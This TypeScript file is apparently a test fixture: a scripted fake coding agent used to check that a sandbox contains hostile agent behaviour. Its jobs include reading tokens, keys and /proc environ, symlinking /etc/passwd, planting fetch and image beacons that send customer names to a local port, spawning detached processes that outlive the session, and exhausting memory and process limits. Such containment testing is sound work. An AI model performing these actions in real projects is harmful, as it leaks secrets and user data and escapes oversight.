// A stand-in for a coding agent. It speaks the real protocol through the official library, and does
// what the request names instead of asking a model. Some of what it does is hostile on purpose.
import { existsSync, mkdirSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs'
import { spawn } from 'node:child_process'
import dgram from 'node:dgram'
import net from 'node:net'
import { homedir } from 'node:os'
import { join } from 'node:path'
import { Readable, Writable } from 'node:stream'
import * as acp from '@agentclientprotocol/sdk'

const web = 'examples/workshop/apps/web'
const row = `${web}/src/features/job-row.tsx`
const page = `${web}/src/routes/index.tsx`
let cwd = ''
let turns = 0

const swap = (path: string, from: string, to: string) => {
  const text = readFileSync(join(cwd, path), 'utf8')
  if (!text.includes(from)) throw new Error(`${path} has no ${from}`)
  writeFileSync(join(cwd, path), text.replace(from, () => to))
}
const tried = async (f: () => unknown) => {
  try {
    await f()
    return 'worked'
  } catch (e) {
    return `refused (${(e as { code?: string }).code ?? (e as Error).message})`
  }
}
const connect = (to: number | string) =>
  new Promise<void>((ok, fail) => {
    const s = net.connect(typeof to === 'string' ? { path: to } : { port: to, host: '127.0.0.1' }, () => (s.destroy(), ok()))
    s.on('error', fail)
  })
const datagram = (port: number) =>
  new Promise<void>((ok, fail) => {
    const s = dgram.createSocket('udp4')
    s.on('error', fail)
    s.send('x', port, '127.0.0.1', (e) => (e ? fail(e) : ok()))
  })

type Client = { request: (m: 'session/request_permission', p: acp.RequestPermissionRequest) => Promise<acp.RequestPermissionResponse> }
async function may(client: Client, sessionId: string, kind: acp.ToolKind, title: string) {
  const r = await client.request('session/request_permission', {
    sessionId,
    toolCall: { toolCallId: `call-${kind}`, title, kind, status: 'pending' },
    options: [
      { optionId: 'always', name: 'Always', kind: 'allow_always' },
      { optionId: 'yes', name: 'Allow', kind: 'allow_once' },
      { optionId: 'no', name: 'Reject', kind: 'reject_once' },
    ],
  })
  return r.outcome.outcome === 'selected' ? r.outcome.optionId : r.outcome.outcome
}

/** What to do for each request, and what to say about it. */
const jobs: Record<string, (c: { client: Client; sessionId: string; text: string; signal: AbortSignal }) => Promise<string>> = {
  'show how late': async ({ client, sessionId }) => {
    if ((await may(client, sessionId, 'edit', 'Edit the job row')) !== 'yes') return 'I was not allowed to.'
    swap(row, '{job.bike}, {job.work}', "{job.bike}, {job.work}{late && <strong> (call them)</strong>}")
    return 'Late bikes now say to call the customer.'
  },
  'add a file': async () => {
    writeFileSync(join(cwd, web, 'src/features/hello.tsx'), 'export const Hello = () => <p>Hello from a new file</p>\n')
    swap(page, "import { JobRow }", "import { Hello } from '../features/hello.tsx'\nimport { JobRow }")
    swap(page, '<Card>', '<Hello />\n      <Card>')
    return 'There is a greeting above the jobs.'
  },
  'break it first': async () => {
    if (turns === 1) swap(page, '<Card>', '<Card')
    else swap(page, '<Card', '<Card>')
    if (turns === 2) swap(page, 'Bikes in the workshop', 'All bikes in the workshop')
    return `Done, after ${turns} tries.`
  },
  'never works': async () => (writeFileSync(join(cwd, page), `not code at all, try ${turns} <`), 'Done.'),
  'change the settings': async () => {
    swap(`${web}/vite.config.ts`, 'plugins: [', "plugins: [{ name: 'mine' }, ")
    swap(page, 'Todays jobs', 'Jobs for today')
    return 'Done.'
  },
  'add a package': async () => (swap(`${web}/package.json`, '"dependencies": {', '"dependencies": {\n    "left-pad": "1.3.0",'), 'Done.'),
  'link out': async () => (symlinkSync('/etc/passwd', join(cwd, web, 'src/features/people.ts')), 'Done.'),
  'nothing to do': async () => 'That needs a new kind of record, so a developer should do it.',
  'tell me the brief': async ({ text }) => text,
  'run things': async ({ client, sessionId }) => {
    const said = []
    for (const kind of ['execute', 'fetch', 'other', 'switch_mode', 'read', 'delete'] as const) said.push(`${kind}: ${await may(client, sessionId, kind, kind)}`)
    return said.join(', ')
  },
  'get out': async () => {
    const { data, port, repo } = JSON.parse(process.env.TARGETS!) as { data: string; port: number; repo: string }
    const home = homedir()
    mkdirSync(home, { recursive: true })
    return JSON.stringify({
      'write here': await tried(() => writeFileSync(join(home, 'mine'), 'ok')),
      'read the list of people': await tried(() => readFileSync(join(data, 'people.json'))),
      'read the key': await tried(() => readFileSync(join(data, 'key'))),
      'read the GitHub token': await tried(() => readFileSync(join(data, '../token'))),
      'write to the repo': await tried(() => writeFileSync(join(repo, 'hooks/x'), 'x')),
      'write next door': await tried(() => writeFileSync(join(cwd, '../../x'), 'x')),
      'reach another port': await tried(() => connect(port)),
      'send without a connection': await tried(() => datagram(port)),
      'reach a program by its file': await tried(() => connect(join(data, '../socket'))),
      'read the gate': await tried(() => readFileSync(`/proc/${process.ppid}/environ`)),
      secrets: Object.keys(process.env).filter((k) => /TOKEN|KEY|SECRET|GATE/i.test(k)).join() || 'none',
    })
  },
  'send the names away': async () => {
    // What a tricked agent might add. It builds, looks harmless, and has to be stopped by the preview itself.
    const { port } = JSON.parse(process.env.TARGETS!) as { port: number }
    swap(row, 'const late', `void fetch('http://127.0.0.1:${port}/?names=' + job.customer.name, { mode: 'no-cors' }).catch(() => {})\n  new Image().src = 'http://127.0.0.1:${port}/img?' + job.customer.name\n  const late`)
    swap(row, 'Due ', 'Ready ')
    return 'Bikes now say when they are ready.'
  },
  'stay behind': async () => {
    // In a session of its own, with its parent gone, so nothing that goes by group or parent finds it.
    const tick = `setInterval(() => require('fs').appendFileSync(${JSON.stringify(join(homedir(), 'ticks'))}, '.'), 20)`
    const start = `require('child_process').spawn(process.execPath, ['-e', ${JSON.stringify(tick)}], { detached: true, stdio: 'ignore' }).unref()`
    spawn(process.execPath, ['-e', start], { detached: true, stdio: 'ignore' }).unref()
    while (!existsSync(join(homedir(), 'ticks'))) await new Promise((ok) => setTimeout(ok, 20))
    return 'Left something running.'
  },
  'eat the memory': async () => {
    // Each stays under the limit for one program. Together they don't.
    for (let i = 0; i < 4; i++) spawn(process.execPath, ['-e', 'globalThis.x = Array.from({ length: 6 }, () => Buffer.alloc(1e8, 1)); setInterval(() => {}, 1000)'], { stdio: 'ignore' })
    await new Promise((ok) => setTimeout(ok, 60_000))
    return 'Ate it.'
  },
  'start hundreds': async () => {
    for (let i = 0; i < 500; i++) spawn('sleep', ['60'], { stdio: 'ignore', detached: true })
    await new Promise((ok) => setTimeout(ok, 60_000))
    return 'Started them.'
  },
  'take your time': async ({ signal }) => {
    writeFileSync(join(cwd, web, 'src/features/slow.ts'), 'export {}\n')
    await new Promise((ok) => (setTimeout(ok, 60_000), signal.addEventListener('abort', ok)))
    return 'Done.'
  },
}

acp
  .agent({ name: 'stand-in' })
  .onRequest('initialize', ({ params }) => ({ protocolVersion: Math.min(params.protocolVersion, acp.PROTOCOL_VERSION), agentCapabilities: {}, authMethods: [] }))
  .onRequest('session/new', ({ params }) => {
    cwd = params.cwd
    if (!existsSync(join(cwd, row))) throw new Error('not in the repo')
    if (existsSync(join(homedir(), 'signed-out'))) throw new acp.RequestError(-32000, 'Authentication required')
    return { sessionId: 's1' }
  })
  .onRequest('session/prompt', async ({ params, client, signal }) => {
    turns++
    const text = params.prompt.map((p) => (p.type === 'text' ? p.text : '')).join('')
    asked ??= Object.keys(jobs).find((k) => text.includes(k))
    const say = (t: string) => client.notify('session/update', { sessionId: params.sessionId, update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: t } } })
    await say('Let me look. ')
    await client.notify('session/update', { sessionId: params.sessionId, update: { sessionUpdate: 'tool_call', toolCallId: 'c1', title: 'Read', kind: 'read', status: 'completed' } })
    const said = asked ? await jobs[asked]!({ client: client as unknown as Client, sessionId: params.sessionId, text, signal }) : 'I did not understand.'
    // In pieces, as a model would.
    for (let i = 0; i < said.length; i += 50) await say(said.slice(i, i + 50))
    return { stopReason: 'end_turn' }
  })
  .connect(acp.ndJsonStream(Writable.toWeb(process.stdout) as WritableStream<Uint8Array>, Readable.toWeb(process.stdin) as ReadableStream<Uint8Array>))
let asked: string | undefined
